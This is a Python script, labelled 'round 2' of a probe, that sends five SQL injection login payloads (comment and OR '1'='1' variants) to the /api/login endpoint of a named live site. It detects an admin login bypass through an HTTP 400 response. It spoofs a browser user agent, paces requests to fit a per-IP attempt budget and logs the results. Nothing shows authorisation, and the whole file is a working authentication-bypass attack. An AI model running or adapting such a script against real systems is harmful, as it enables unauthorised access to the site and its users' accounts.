#!/usr/bin/env python3
"""g.hotkey.top login username SQLi probe round 2 (MySQL comment variants).
Oracle: any username that resolves to the admin account -> HTTP 400 Turnstile.
Budget: 5 login attempts per runner IP."""
import json, time, urllib.request, urllib.error, datetime

BASE = "https://g.hotkey.top"
OUT = "sqli245619_out2.txt"
L = []

def log(*a):
    s = " ".join(str(x) for x in a)
    L.append(s)
    print(s, flush=True)

def post(path, body, timeout=25):
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(),
        headers={"Content-Type": "application/json", "Accept": "application/json",
                 "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"}, method="POST")
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), time.time() - t0
    except Exception as ex:
        return -1, repr(ex), time.time() - t0

def get(path, timeout=25):
    req = urllib.request.Request(BASE + path, headers={"Accept": "application/json",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Chrome/124.0"}, method="GET")
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), time.time() - t0
    except Exception as ex:
        return -1, repr(ex), time.time() - t0

def main():
    log("SQLI2 START", datetime.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S"))
    st, b, dt = get("/api/health")
    log("[health]", st, repr(b[:80]))
    payloads = [
        ("p_dashdash_sp", "admin' -- "),
        ("p_hash", "admin'#"),
        ("p_or11_admin", "admin' OR '1'='1' -- "),
        ("p_or11_any", "' OR '1'='1' -- "),
        ("p_or11_hash", "admin' OR '1'='1'#"),
    ]
    for name, u in payloads:
        st, b, dt = post("/api/login", {"username": u, "password": "x"})
        log(f"[{name}] user={u!r} -> {st} ({dt:.2f}s) {b[:160]!r}")
        time.sleep(4.5)
    log("SQLI2 DONE", datetime.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S"))
    open(OUT, "w").write("\n".join(L) + "\n")

if __name__ == "__main__":
    try:
        main()
    except Exception as ex:
        log("FATAL", repr(ex))
        open(OUT, "w").write("\n".join(L) + "\n")
